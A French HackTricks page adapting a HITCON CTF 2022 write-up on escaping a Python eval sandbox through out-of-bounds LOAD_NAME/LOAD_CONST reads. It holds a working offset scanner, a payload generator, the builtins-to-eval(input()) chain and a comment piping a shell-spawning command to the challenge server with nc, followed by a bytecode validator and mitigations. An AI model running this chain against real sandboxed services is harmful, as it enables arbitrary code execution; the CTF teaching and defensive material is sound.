# <span class="translation-source-anchor" id="load_name--load_const-opcode-oob-read"></span>Lecture hors limites (OOB) de l’opcode LOAD_NAME / LOAD_CONST

{{#include ../../../banners/hacktricks-training.md}}

Cette page adapte le write-up original de Splitline pour « V O I D » au HITCON CTF 2022 et sa chaîne d’exploitation.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="tldr"></span>En bref <a href="#tldr-2" id="tldr-2"></a>

L’opérande de `LOAD_NAME` ou de `LOAD_CONST` peut lire au-delà d’un tuple `co_names` ou `co_consts` délibérément raccourci. Dans ce défi, des noms factices inaccessibles sont utilisés jusqu’à ce qu’une entrée voisine contienne un attribut utile, comme `__getattribute__`.<sup>[[1]](#references)</sup>

Le reste de la charge utile réutilise le nom ainsi récupéré pour construire une évasion du bac à sable.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="overview"></span>Présentation <a href="#overview-1" id="overview-1"></a>

Le code enveloppeur du défi est court : il compile une expression, puis l’évalue :<sup>[[1]](#references)</sup>

```python
source = input('>>> ')
if len(source) > 13337: exit(print(f"{'L':O<13337}NG"))
code = compile(source, '∅', 'eval').replace(co_consts=(), co_names=())
print(eval(code, {'__builtins__': {}}))
```

L’entrée est compilée en objet code Python, puis l’enveloppeur remplace ses `co_consts` et `co_names` par des tuples vides avant d’appeler `eval`.<sup>[[1]](#references)[[5]](#references)</sup>

Toute instruction générée qui indexe encore l’une de ces tables peut faire planter l’interpréteur ou exposer un pointeur vers un objet adjacent, selon la compilation.<sup>[[1]](#references)</sup>

### Lecture hors limites <a href="#out-of-bound-read" id="out-of-bound-read"></a>

Comment le défaut de segmentation se produit-il ?

Pour une expression de liste telle que `[a, b, c]`, le compilateur émet des instructions `LOAD_NAME` dont les opérandes se suivent :<sup>[[1]](#references)[[2]](#references)</sup>

```
  1           0 LOAD_NAME                0 (a)
              2 LOAD_NAME                1 (b)
              4 LOAD_NAME                2 (c)
              6 BUILD_LIST               3
              8 RETURN_VALUE
```

Si `co_names` est remplacé par `()`, le bytecode contient toujours `LOAD_NAME 2` ; un accès au tuple sans vérification peut donc récupérer un pointeur situé hors du tuple au lieu de lever `IndexError`.<sup>[[1]](#references)[[3]](#references)</sup>

`LOAD_NAME` et `LOAD_CONST` sont les primitives essentielles ici : leurs opérandes entiers sélectionnent respectivement des entrées de `co_names` et de `co_consts`.<sup>[[1]](#references)[[2]](#references)</sup>

Dans le mécanisme de distribution de CPython, `LOAD_CONST` récupère l’entrée sélectionnée du tuple et l’empile ; les versions de production utilisent un accesseur de tuple sans vérification :<sup>[[3]](#references)</sup>

```c
case TARGET(LOAD_CONST): {
    PREDICTED(LOAD_CONST);
    PyObject *value = GETITEM(consts, oparg);
    Py_INCREF(value);
    PUSH(value);
    FAST_DISPATCH();
}
```

Testez des opérandes `LOAD_NAME` croissants sur l’interpréteur cible afin de repérer les entrées utiles. Splitline a observé des décalages utiles supérieurs à 700 dans l’environnement du défi, mais la disposition dépend de la compilation ; un débogueur peut aider à examiner la mémoire environnante.<sup>[[1]](#references)</sup>

### Génération de l’exploit <a href="#generating-the-exploit" id="generating-the-exploit"></a>

Une fois qu’un décalage fournit un nom utile, placez la recherche hors limites dans une expression inaccessible et référencez le même emplacement de `co_names` depuis un accès à un attribut accessible.<sup>[[1]](#references)</sup>

Par exemple, si le décalage 5 fournit `__getattribute__`, gardez ce nom à l’emplacement 5 tandis que la branche fausse effectue la recherche utile :<sup>[[1]](#references)</sup>

```python
[a,b,c,d,e,__getattribute__] if [] else [
    [].__getattribute__
    # you can get the __getattribute__ method of list object now!
]
```

> Le texte récupéré n’a pas besoin d’être `__getattribute__` ; tout identifiant adapté à la charge utile peut occuper cet emplacement.<sup>[[1]](#references)</sup>

Le compilateur réutilise un emplacement de `co_names` pour chaque occurrence répétée d’un même nom, comme le montre le désassemblage :<sup>[[1]](#references)[[2]](#references)</sup>

```python
              0 BUILD_LIST               0
              2 POP_JUMP_IF_FALSE       20
        >>    4 LOAD_NAME                0 (a)
        >>    6 LOAD_NAME                1 (b)
        >>    8 LOAD_NAME                2 (c)
        >>   10 LOAD_NAME                3 (d)
        >>   12 LOAD_NAME                4 (e)
        >>   14 LOAD_NAME                5 (__getattribute__)
             16 BUILD_LIST               6
             18 RETURN_VALUE
             20 BUILD_LIST               0
        >>   22 LOAD_ATTR                5 (__getattribute__)
             24 BUILD_LIST               1
             26 RETURN_VALUE
```

Comme `LOAD_ATTR` résout lui aussi son nom via `co_names`, la branche accessible peut réutiliser cet emplacement ; les opérandes empaquetés des versions plus récentes de CPython sont décrits dans les notes de version ci-dessous.<sup>[[1]](#references)[[2]](#references)</sup>

Les petits entiers non négatifs peuvent être produits à partir d’expressions booléennes sans constantes :<sup>[[1]](#references)</sup>

- 0 : not \[\[]]
- 1 : non \[]
- 2 : (non \[]) + (non \[])
- ...

### <span class="translation-source-anchor" id="exploit-script"></span>Script d’exploitation <a href="#exploit-script-1" id="exploit-script-1"></a>

L’exploit d’origine utilisait des noms plutôt que des constantes afin de respecter la limite de longueur du défi.<sup>[[1]](#references)</sup>

Cet utilitaire analyse les décalages de noms candidats en construisant un objet code avec un tuple `co_names` vide.<sup>[[1]](#references)</sup>

```python
from types import CodeType
from opcode import opmap
from sys import argv


class MockBuiltins(dict):
    def __getitem__(self, k):
        if type(k) == str:
            return k


if __name__ == '__main__':
    n = int(argv[1])

    code = [
        *([opmap['EXTENDED_ARG'], n // 256]
          if n // 256 != 0 else []),
        opmap['LOAD_NAME'], n % 256,
        opmap['RETURN_VALUE'], 0
    ]

    c = CodeType(
        0, 0, 0, 0, 0, 0,
        bytes(code),
        (), (), (), '<sandbox>', '<eval>', 0, b'', ()
    )

    ret = eval(c, {'__builtins__': MockBuiltins()})
    if ret:
        print(f'{n}: {ret}')

# for i in $(seq 0 10000); do python find.py $i ; done
```

Le générateur ci-dessous associe les décalages récupérés à des noms et produit la charge utile au niveau du code source.<sup>[[1]](#references)</sup>

```python
import sys
import unicodedata


class Generator:
    # get numner
    def __call__(self, num):
        if num == 0:
            return '(not[[]])'
        return '(' + ('(not[])+' * num)[:-1] + ')'

    # get string
    def __getattribute__(self, name):
        try:
            offset = None.__dir__().index(name)
            return f'keys[{self(offset)}]'
        except ValueError:
            offset = None.__class__.__dir__(None.__class__).index(name)
            return f'keys2[{self(offset)}]'


_ = Generator()

names = []
chr_code = 0
for x in range(4700):
    while True:
        chr_code += 1
        char = unicodedata.normalize('NFKC', chr(chr_code))
        if char.isidentifier() and char not in names:
            names.append(char)
            break

offsets = {
    "__delitem__": 2800,
    "__getattribute__": 2850,
    '__dir__': 4693,
    '__repr__': 2128,
}

variables = ('keys', 'keys2', 'None_', 'NoneType',
             'm_repr', 'globals', 'builtins',)

for name, offset in offsets.items():
    names[offset] = name

for i, var in enumerate(variables):
    assert var not in offsets
    names[792 + i] = var


source = f'''[
({",".join(names)}) if [] else [],
None_ := [[]].__delitem__({_(0)}),
keys := None_.__dir__(),
NoneType := None_.__getattribute__({_.__class__}),
keys2 := NoneType.__dir__(NoneType),
get := NoneType.__getattribute__,
m_repr := get(
    get(get([],{_.__class__}),{_.__base__}),
    {_.__subclasses__}
)()[-{_(2)}].__repr__,
globals := get(m_repr, m_repr.__dir__()[{_(6)}]),
builtins := globals[[*globals][{_(7)}]],
builtins[[*builtins][{_(19)}]](
    builtins[[*builtins][{_(28)}]](), builtins
)
]'''.strip().replace('\n', '').replace(' ', '')

print(f"{len(source) = }", file=sys.stderr)
print(source)

# (python exp.py; echo '__import__("os").system("sh")'; cat -) | nc challenge.server port
12345678910111213141516171819202122232425262728293031323334353637383940414243444546474849505152535455565758596061626364656667686970717273
```

À haut niveau, la charge utile générée récupère les variables globales d’une fonction, retrouve `builtins`, puis appelle `eval(input())`.<sup>[[1]](#references)</sup>

```python
getattr = (None).__getattribute__('__class__').__getattribute__
builtins = getattr(
  getattr(
    getattr(
      [].__getattribute__('__class__'),
    '__base__'),
  '__subclasses__'
  )()[-2],
'__repr__').__getattribute__('__globals__')['builtins']
builtins['eval'](builtins['input']())
```

---

### <span class="translation-source-anchor" id="version-notes-and-affected-opcodes-python-311313"></span>Notes de version et opcodes concernés (Python 3.11–3.13)

- Sous CPython 3.11–3.13, les instructions utilisent toujours des opérandes entiers pour indexer les tables de constantes et de noms de l’objet code. Si l’un des tuples est plus court que l’index référencé, un accès non vérifié peut lire un pointeur d’objet adjacent et provoquer un plantage ou agir sur cet objet ; le comportement exact dépend de la compilation de l’interpréteur.<sup>[[2]](#references)[[3]](#references)</sup>
  - `LOAD_CONST consti` et (à partir de 3.12) `RETURN_CONST consti` lisent `co_consts[consti]`.<sup>[[2]](#references)</sup>
  - Les instructions utilisant directement la table des noms comprennent `LOAD_NAME`, `STORE_NAME`, `DELETE_NAME`, `STORE_GLOBAL`, `DELETE_GLOBAL`, `IMPORT_NAME`, `IMPORT_FROM`, `STORE_ATTR`, `DELETE_ATTR`, et (à partir de 3.12) `LOAD_FROM_DICT_OR_GLOBALS`.<sup>[[2]](#references)</sup>
  - `LOAD_GLOBAL namei` et `LOAD_ATTR namei` utilisent `co_names[namei >> 1]` ; le bit de poids faible contrôle le comportement NULL/méthode documenté. (À partir de 3.12) `LOAD_SUPER_ATTR namei` utilise `co_names[namei >> 2]` et encode deux indicateurs dans ses bits de poids faible.<sup>[[2]](#references)</sup>
- Python 3.11+ a introduit des caches adaptatifs/intégrés qui ajoutent des entrées `CACHE` masquées entre les instructions. Le bytecode créé manuellement doit tenir compte de ces entrées lors de la construction de `co_code`.<sup>[[2]](#references)</sup>

Conséquence pratique : la disposition du bytecode et les décalages récupérés dépendent de la version et de la compilation. Testez la technique et toute charge utile générée avec la version de CPython cible avant de vous y fier.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="quick-scanner-for-useful-oob-indexes-311312-compatible"></span>Analyseur rapide des index OOB utiles (compatible 3.11+/3.12+)

Si vous préférez rechercher directement des objets intéressants à partir du bytecode plutôt qu’au niveau du code source, vous pouvez générer des objets code minimaux et tester les index par force brute. L’utilitaire ci-dessous insère des caches intégrés en fonction des métadonnées `dis` de l’interpréteur cible.<sup>[[2]](#references)</sup>

```python
import dis, types

def assemble(ops):
    # ops: list of (opname, arg) pairs
    cache = bytes([dis.opmap.get("CACHE", 0), 0])
    out = bytearray()
    for op, arg in ops:
        opc = dis.opmap[op]
        out += bytes([opc, arg])
        # Python >=3.11 inserts per-opcode inline cache entries
        ncache = getattr(dis, "_inline_cache_entries", {}).get(opc, 0)
        out += cache * ncache
    return bytes(out)

# Reuse an existing function's code layout to simplify CodeType construction
base = (lambda: None).__code__

# Example: probe co_consts[i] with LOAD_CONST i and return it
# co_consts/co_names are intentionally empty so LOAD_* goes OOB

def probe_const(i):
    code = assemble([
        ("RESUME", 0),          # 3.11+
        ("LOAD_CONST", i),
        ("RETURN_VALUE", 0),
    ])
    c = base.replace(co_code=code, co_consts=(), co_names=())
    try:
        return eval(c)
    except Exception:
        return None

for idx in range(0, 300):
    obj = probe_const(idx)
    if obj is not None:
        print(idx, type(obj), repr(obj)[:80])
```

Remarques
- Pour sonder les noms à la place, remplacez `LOAD_CONST` par `LOAD_NAME`/`LOAD_GLOBAL`/`LOAD_ATTR` et adaptez l’utilisation de la pile ainsi que l’opérande encodé pour l’opcode cible.<sup>[[2]](#references)</sup>
- Utilisez `EXTENDED_ARG` ou plusieurs octets de `arg` pour atteindre des index >255, si nécessaire. Cet utilitaire ne produit que l’octet de poids faible de l’opérande ; les index plus grands nécessitent donc une construction directe des octets ou plusieurs chargements.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="minimal-bytecode-only-rce-pattern-co_consts-oob--builtins--evalinput"></span>Schéma RCE minimal en bytecode uniquement (OOB de co_consts → builtins → eval/input)

Une fois identifié un index `co_consts` qui renvoie le module builtins, vous pouvez reconstruire `eval(input())` sans `co_names` en manipulant la pile. La documentation du CTF B01lers 2024 `awpcode` décrit ce même schéma de lecture OOB.<sup>[[4]](#references)</sup>

```python
# Build co_code that:
# 1) LOAD_CONST <builtins_idx> → push builtins module
# 2) Use stack shuffles and BUILD_TUPLE/UNPACK_EX to peel strings like 'input'/'eval'
#    out of objects living nearby in memory (e.g., from method tables),
# 3) BINARY_SUBSCR to do builtins["input"] / builtins["eval"], CALL each, and RETURN_VALUE
# This pattern is the same idea as the high-level exploit above, but expressed in raw bytecode.
```

Cette approche reposant uniquement sur la pile est utile lorsqu’un défi vous donne le contrôle direct de `co_code` tout en imposant `co_consts=()` et `co_names=()` ; elle évite les astuces au niveau du code source et permet de réduire la taille des charges utiles grâce aux opérations sur la pile et aux constructeurs de tuples du bytecode.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="defensive-checks-and-mitigations-for-sandboxes"></span>Vérifications défensives et mesures d’atténuation pour les environnements sandbox

Si vous écrivez un environnement sandbox Python qui compile ou évalue du code non fiable, ne comptez pas sur CPython pour vérifier les limites des indices de tuple utilisés par le bytecode. Validez les objets code avant de les exécuter.<sup>[[2]](#references)[[3]](#references)</sup>

Validateur pratique (rejette les accès hors limites à co_consts/co_names).<sup>[[2]](#references)</sup>

```python
import dis

def max_name_index(code):
    max_idx = -1
    direct_name_ops = {
        "LOAD_NAME", "STORE_NAME", "DELETE_NAME", "STORE_GLOBAL", "DELETE_GLOBAL",
        "IMPORT_NAME", "IMPORT_FROM", "STORE_ATTR", "DELETE_ATTR",
        "LOAD_FROM_DICT_OR_GLOBALS",
    }
    for ins in dis.get_instructions(code):
        if ins.opname in direct_name_ops | {"LOAD_ATTR", "LOAD_GLOBAL", "LOAD_SUPER_ATTR"}:
            namei = ins.arg or 0
            # 3.11+: LOAD_ATTR/LOAD_GLOBAL pack one flag; LOAD_SUPER_ATTR packs two.
            if ins.opname in {"LOAD_ATTR", "LOAD_GLOBAL"}:
                namei >>= 1
            elif ins.opname == "LOAD_SUPER_ATTR":
                namei >>= 2
            max_idx = max(max_idx, namei)
    return max_idx

def max_const_index(code):
    return max([ins.arg for ins in dis.get_instructions(code)
                if ins.opname in {"LOAD_CONST", "RETURN_CONST"}] + [-1])

def validate_code_object(code: type((lambda:0).__code__)):
    if max_const_index(code) >= len(code.co_consts):
        raise ValueError("Bytecode refers to const index beyond co_consts length")
    if max_name_index(code) >= len(code.co_names):
        raise ValueError("Bytecode refers to name index beyond co_names length")

# Example use in a sandbox:
# src = input(); c = compile(src, '<sandbox>', 'exec')
# c = c.replace(co_consts=(), co_names=())       # if you really need this, validate first
# validate_code_object(c)
# eval(c, {'__builtins__': {}})
```

Autres mesures d’atténuation envisageables
- N’autorisez pas l’appel arbitraire à `CodeType.replace(...)` sur des données non fiables, ou ajoutez des vérifications structurelles strictes à l’objet code obtenu.
- Envisagez d’exécuter le code non fiable dans un processus distinct avec un environnement sandbox au niveau du système d’exploitation (seccomp, objets de travail, conteneurs), plutôt que de vous fier à la sémantique de CPython.

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Article de Splitline sur le HITCON CTF 2022, « V O I D » (origine de cette technique et aperçu général de la chaîne d’exploitation)](https://blog.splitline.tw/hitcon-ctf-2022/)
- [2] [Documentation de `dis` pour Python 3.13 (indices de bytecode, opérandes de noms empaquetés et caches en ligne)](https://docs.python.org/3.13/library/dis.html)
- [3] [Macros d’accès aux tuples de CPython 3.13.5 (`GETITEM`)](https://github.com/python/cpython/blob/v3.13.5/Python/ceval_macros.h#L133-L143)
- [4] [Article sur le défi `awpcode` du B01lers CTF 2024 (CygnusX)](https://github.com/b01lers/b01lers-ctf-2024-public/tree/main/misc/awpcode)
- [5] [API C de Python : objets code](https://docs.python.org/3/c-api/code.html)

{{#include ../../../banners/hacktricks-training.md}}
